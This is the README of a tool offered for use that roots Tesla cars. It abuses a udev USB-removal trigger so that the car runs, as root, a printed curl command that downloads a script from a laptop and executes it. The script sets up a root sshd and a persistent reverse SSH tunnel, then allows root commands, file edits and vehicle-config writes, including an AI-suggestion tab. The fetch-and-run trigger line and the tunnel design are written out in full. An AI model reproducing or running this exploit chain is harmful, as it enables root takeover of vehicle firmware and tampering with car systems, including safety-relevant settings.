# Car Root SSH

A "Tesla car one-click Root + reverse SSH channel" implemented in pure Python + a single-file Web UI. This implementation is merged into the existing tool's third top tab **"Car Root SSH"**, works on macOS / Windows / Linux, and needs no compilation.

## One-click launch

Double-click **`启动 Tesla USB Root.command`** (macOS) or **`启动 Tesla USB Root.bat`** (Windows) to start the tool, then click the top tab **"Car Root SSH"** (`http://127.0.0.1:8686/?view=rootssh`). Or from the command line:

```bash
python3 app.py --view rootssh
```

## What it does

It reuses the same `udev REMOVE_CMD` trigger chain as Tesla-CMD, but everything is done by clicking buttons in the GUI:

1. On the computer pick a NIC **on the same Wi-Fi subnet as the car** (the GUI shows IP and MAC; the default-route private NIC is marked "preferred").
2. Pick a **dedicated USB drive** (shares the same pre-checks and backups as "USB Root write": 512 B sector, MBR, unallocated tail, external USB; only the whole-disk `N-2` sector is written, in-drive files untouched).
3. Click "**One-click build USB and start SSH**":
   - generates `fixip.sh` (containing this tool's newly generated `id_tesla` public key, `id_rev` private key, computer IP/MAC, ports);
   - starts the local HTTP service `selected-NIC-IP:8000` (serves `/fixip.sh` only to requests with `?t=<random token>`);
   - starts the local reverse SSH service `0.0.0.0:2222` (`asyncssh`, accepts only `rev` user + `id_rev` public key, allows only forwarding `127.0.0.1:2200/2201`);
   - writes the trigger command into the USB `N-2` sector via the existing write channel (auto-backs up the original sector, prompts admin, reads back byte-for-byte).
4. Insert the USB into the car's USB port, wait 3–5 s, then remove it: the trigger command the car runs as UID 0 is
   ```sh
   /bin/sh -c 'for H in <computer-IP>; do curl -fsS -m 3 -o /home/tesla/fixip.new http://$H:8000/fixip.sh?t=<random token> && chmod 755 /home/tesla/fixip.new && mv /home/tesla/fixip.new /home/tesla/fixip.sh && sh /home/tesla/fixip.sh && exit; done'
   ```
   (~250 bytes, well under the 474-byte limit.)
5. `fixip.sh` on the car:
   - writes `authorized_keys` (`id_tesla` public key) and `/home/tesla/.ssh/id_rev`;
   - starts a standalone `sshd` listening only on `127.0.0.1:2222` (`PasswordAuthentication no`, public key only);
   - launches `/home/tesla/revwatch.sh` as a daemon via `setsid`: if 2222 isn't up it restarts `sshd`, and builds the reverse tunnel with `ssh -R 127.0.0.1:2200:127.0.0.1:2222 rev@<computer-IP>`; it prefers the current IP for the computer MAC in the ARP table, then falls back to the IP list; retries every 3 s on disconnect.
6. Once the computer-side tunnel `127.0.0.1:2200` is connected (status bar shows "Car tunnel 2200: connected"), click "Enter Root SSH" to open a local terminal, or use pages ②–⑤ directly.

Car-side files: `/home/tesla/fixip.sh`, `revwatch.sh`, `revwatch.log`, `.ssh/{authorized_keys,id_rev,sshd_tesla.conf}`; `/tmp/rev_res.txt`, `/tmp/sshd_tesla.log`, `/tmp/revwatch.pid`.

## The five tabs

| Tab | What it does |
| --- | --- |
| **① USB / SSH channel** | pick NIC (IP/MAC) and USB → one-click build / start SSH channel only / enter Root SSH / stop background service; sector check (reads and parses the USB `N-2` sector's current command), restore USB original sector; right side shows the `asyncssh` dependency, HTTP / reverse-SSH / tunnel status, current SSH command, run logs |
| **② Car config switches** | once connected, auto-calls the car's `/usr/local/bin/ldvs` to pull the full config and merges it with the built-in 320-candidate table showing real current values; search by key name / description / module, filter by category and module, show only changed; select then "open (true)" / "close (false)" or write a custom value (via `sdv` with read-back); old values recorded to `config_changes.csv` before writing, initial values saved to `initial_config.json`, with "restore this", "restore all initial values", "export CSV", "probe sdv / ldvs". When the car is offline you can only browse built-in defaults, not write |
| **③ Custom commands** | single-line commands run on the car via `ssh root@127.0.0.1 -p 2200`, output and errors echoed live (streaming polling), default 120 s timeout, stoppable anytime; ↑ / ↓ history; built-in shortcuts for system info, disk, memory, `ldvs`, `uptime/uname` |
| **④ File management** | default `/home/tesla`, browse directories, go up, jump by absolute path; double-click a directory to enter, double-click a text file to open in the editor (≤ 1 MB); auto-copies the original to `.bak` before saving, "restore .bak"; upload (≤ 8 MB) and export selected files (≤ 8 MB); paths must be absolute and are normalized via `posixpath.normpath` |
| **⑤ AI-assisted edits** | uses your own OpenAI-compatible relay (`/v1` address, API key, model name, stored only locally in `rootssh_runtime/ai_config.json`, masked in the GUI). After you enter a request, the AI only picks from the 320 built-in candidates and suggests values; **it cannot write to the car directly**; each suggested value is editable, and after ticking you "confirm write" which goes through `sdv` + read-back per item and records the result. Falls back to local keyword matching when no AI is configured (also candidates only). Suggestion rules: language → `en_US`, disable/close → `false`, otherwise → `true` |

## Ports and dependencies

| Item | Location | Notes |
| --- | --- | --- |
| GUI / API | computer `127.0.0.1:8686` (auto-increments if taken) | listens only on loopback |
| HTTP dispatch | computer `selected-NIC-IP:8000` | binds only the selected NIC IP; responds only to `GET /fixip.sh` with `?t=<random token>` for the car to download; change via `ROOTSSH_HTTP_PORT` |
| Reverse SSH service | computer `0.0.0.0:2222` | only `rev` user + `id_rev` public key; allows only `127.0.0.1/::1` `2200/2201` port forwarding; change via `ROOTSSH_REV_PORT` |
| Reverse tunnel | computer `127.0.0.1:2200` (backup `2201`) | forwards to the car's `127.0.0.1:2222` |
| Car standalone sshd | car `127.0.0.1:2222` | loopback only, public-key auth, `PermitRootLogin yes` |
| Optional dependency | `asyncssh` | needed by the reverse SSH service; GUI "install asyncssh" runs `python -m pip install --target rootssh_runtime/pydeps asyncssh` (~18 MB, doesn't pollute system Python, needs network). Without it HTTP:8000 still works but reverse-SSH / tunnel don't |

Runtime-overridable env vars: `ROOTSSH_RUNTIME` (default `rootssh_runtime/`), `ROOTSSH_HTTP_PORT`, `ROOTSSH_REV_PORT`.

## Runtime files

`rootssh_runtime/` is gitignored and regenerated each run; deleting it regenerates the keys (the old USB is invalidated and must be rebuilt):

| Path | Contents |
| --- | --- |
| `keys/id_tesla`, `id_tesla.pub` | key pair for logging into the car (`ssh -i … -p 2200 root@127.0.0.1`) |
| `keys/id_rev`, `id_rev.pub` | key pair for the car's reverse tunnel (only allows `2200/2201` forwarding) |
| `keys/host_rev_key`, `host_rev_key.pub` | host key for the local reverse SSH service |
| `fixip.sh`, `fixip_meta.json` | the script currently dispatched to the car and its meta (IP/MAC/generated time) |
| `agent_srv.log`, `rev_ssh.log` | HTTP dispatch and reverse SSH service logs |
| `backups/initial_config.json` | first-read car config initial values (for restore) |
| `backups/config_changes.csv` | per config write: time, key, old value, new value, success, note |
| `exports/` | config table from "export CSV" |
| `ai_config.json` | AI relay config (contains the API key, plaintext locally, mode `0600`; don't commit or share) |
| `pydeps/` | one-click installed `asyncssh` and its deps |

## Security design

- The GUI and API listen only on `127.0.0.1` and validate `Host`/`Origin` plus the page-injected random `X-Tesla-USB-Root-Token`; externally reachable are only `selected-NIC-IP:8000` with the random-token `fixip.sh` and `:2222` (accepts only `rev` user + `id_rev` public key, forwarding whitelist only `127.0.0.1:2200/2201`).
- Each install generates new keys; `fixip.sh` at runtime only writes `/home/tesla/.ssh` and `/tmp`, not the system partition.
- USB writes still go through the main tool's `helper.py` elevation channel: the server recomputes the payload, re-checks 512 B sector / MBR / unallocated tail / not inside a partition, backs up the original `N-2` sector before writing, and reads back SHA-256 after; refuses repeated writes while the same USB has an unrestored record.
- Config writes only allow keys from the built-in candidate table; values must be valid printable single-line text; read back immediately after writing (boolean equivalence like `1` vs `true` counts as matching); mismatches error clearly and are recorded in the CSV.
- File saves and uploads both back up to `.bak` first; remote paths must be absolute and normalized, rejecting NUL / newline and other control characters.
- The AI only "picks entries from the candidate table + suggests values"; all writes must be ticked and confirmed in the GUI and still go through `sdv` + read-back; with no AI configured it makes no external requests.
- All endpoints have request-body size limits and parameter validation; `/api/rootssh/files/*` reads are read-only, paths entered explicitly by the user and must be absolute.

## Known limits and notes

- **Not verified on a real car / real Tesla firmware.** Current verification runs the whole chain in a Debian container simulating the car (`sshd` + fake `ldvs`/`sdv`); on first real-car use, park, confirm item by item, do read-only operations (status, config read) first, then try writing.
- The car and computer must be on the **same reachable Wi-Fi / LAN** (no AP isolation). After changing Wi-Fi or the computer IP you must "one-click build" the USB again; don't use public or untrusted Wi-Fi (HTTP dispatch and tunnel are plaintext / LAN direct; use only on a trusted home network).
- The trigger depends on the firmware still having the `REMOVE_CMD` path (fixed since `2026.38.5.13`, see main README); after a car reboot the `/tmp` `sshd`/`revwatch` need the USB re-plugged to retrigger, and `revwatch.sh` itself has no boot autostart.
- On Windows the generated `fixip.sh` is forced to LF (not relying on the system default newline) so the car's `/bin/sh` can run it directly; after upgrading from an older version, re-"one-click build USB" to replace the old CRLF script.
- `ldvs` / `sdv` are the car's own tools; some derived config may be auto-restored by the car after reboot; record the initial values before changing, and use "restore all initial values" to revert.
- Commands and file management are both **root**; don't change driving-safety config, don't use while driving; don't use to lift driving restrictions or for mileage / subscription violations.
- AI output may be inaccurate: it only selects from the 320 candidates; confirm each suggested value before writing; the API key is stored plaintext locally in `rootssh_runtime/ai_config.json` — don't commit or share that directory.
- The built-in candidate table is compiled from public material; whether a specific key takes effect on your model / firmware is determined by the real car's `ldvs` output.

## Troubleshooting

| Symptom | Fix |
| --- | --- |
| Service status shows "missing asyncssh" | click "install asyncssh" (needs network, installs to `rootssh_runtime/pydeps`, doesn't modify system Python); or run the pip command the GUI shows, then restart the tool |
| One-click build reports "USB write failed" | see the GUI error: authorization cancelled, USB failed pre-check, USB has an unrestored write record (click "restore USB original sector" first), or the disk is busy |
| Tunnel never connects | ① confirm car and computer are on the same subnet and reachable: the URL in the GUI trigger command (with `?t=` random token) should download; ② confirm the computer firewall allows inbound 8000 / 2222; ③ check `/home/tesla/revwatch.log` on the car (via ④ file management or re-get a shell); ④ confirm phone hotspot / router has no AP isolation; ⑤ after changing Wi-Fi rebuild the USB |
| Tunnel drops after car reboot | re-plug the dedicated USB once (`/tmp` sshd and revwatch disappear on reboot) |
| "Enter Root SSH" won't open a terminal | the computer needs an `ssh` client; you can also copy the SSH command on the right and run it manually |
| `ssh -p 2200` only shows `Warning: Permanently added '[127.0.0.1]:2200'` | that line is the **host key** notice (because the command carries `StrictHostKeyChecking=no`), not a login public-key mismatch; a following `Permission denied (publickey)` is what means the car doesn't accept `id_tesla`. Confirm you use the current program dir's `rootssh_runtime/keys/id_tesla`, don't mix old copies; then re-"one-click build USB" and plug/unplug to let the car update `/home/tesla/.ssh/authorized_keys`. You can check the key pair locally with `ssh-keygen -y -f <id_tesla>` and `ssh-keygen -lf <id_tesla>.pub` (the program also auto-verifies and rebuilds a mismatched `.pub` at startup). |
| Config list empty / shows defaults | the tunnel isn't connected or the car has no `ldvs`; you're in offline read-only state and can't write; after connecting click "re-read" |
| Config write reports "read-back mismatch" | the car may have ignored/rewritten the key, or it's a read-only derived item; recorded in `rootssh_runtime/backups/config_changes.csv`; use "restore this" or "restore all initial values" |
| Port occupied | the GUI port auto-increments; 8000 / 2222 can be changed via `ROOTSSH_HTTP_PORT` / `ROOTSSH_REV_PORT` then restart the service |

## HTTP API (for extension / debugging)

All endpoints are `POST` (except status ones), JSON request/response, listening only on `127.0.0.1`:

- Channel: `/api/rootssh/nics`, `/api/rootssh/start`, `/api/rootssh/stop`, `/api/rootssh/make-usb`, `/api/rootssh/inspect`, `/api/rootssh/restore`, `/api/rootssh/open-terminal`, `/api/rootssh/install-deps`; status `GET /api/rootssh/status`, `GET /api/rootssh/config` (built-in candidate table)
- Config: `GET /api/rootssh/config` read; `/api/rootssh/config/{write,restore,restore-all,export,probe}`
- Commands: `/api/rootssh/exec`, `/api/rootssh/exec/stop`, `GET /api/rootssh/exec/status?id=…`
- Files: `/api/rootssh/files/{list,read,save,restore,upload,download}`
- AI: `/api/rootssh/ai/{config,test,match,write}`

The `rootssh` field of `/api/state` aggregates NICs, service status, dependencies, fixip meta, AI config (redacted) and tunnel status.

## Tests

```bash
python3 -m unittest tests.test_rootssh_kit tests.test_rootssh_ops tests.test_rootssh_api -v
```

- `tests/test_rootssh_kit.py`: NIC/private-net detection, key generation and permissions, trigger-command byte limit, `fixip.sh` rendering and placeholders, HTTP dispatch, reverse SSH service (with `asyncssh` it actually starts the service and builds the tunnel with `ssh -R`, verifying the port whitelist), N-2 sector check and trigger-command recognition.
- `tests/test_rootssh_ops.py`: candidate table, `ldvs`/`sdv` parsing and escaping, config read/write read-back verify and restore, CSV log, command jobs, file list/read-write/`.bak`/upload-download and path validation, AI config redaction, local matching, AI result parsing and per-item write.
- `tests/test_rootssh_api.py`: each API route's parameter validation, error codes and redaction (no real sudo / network / car needed).

Without `asyncssh` the live tunnel case is skipped automatically; with `asyncssh` installed (or `PYTHONPATH=rootssh_runtime/pydeps`) it runs in full.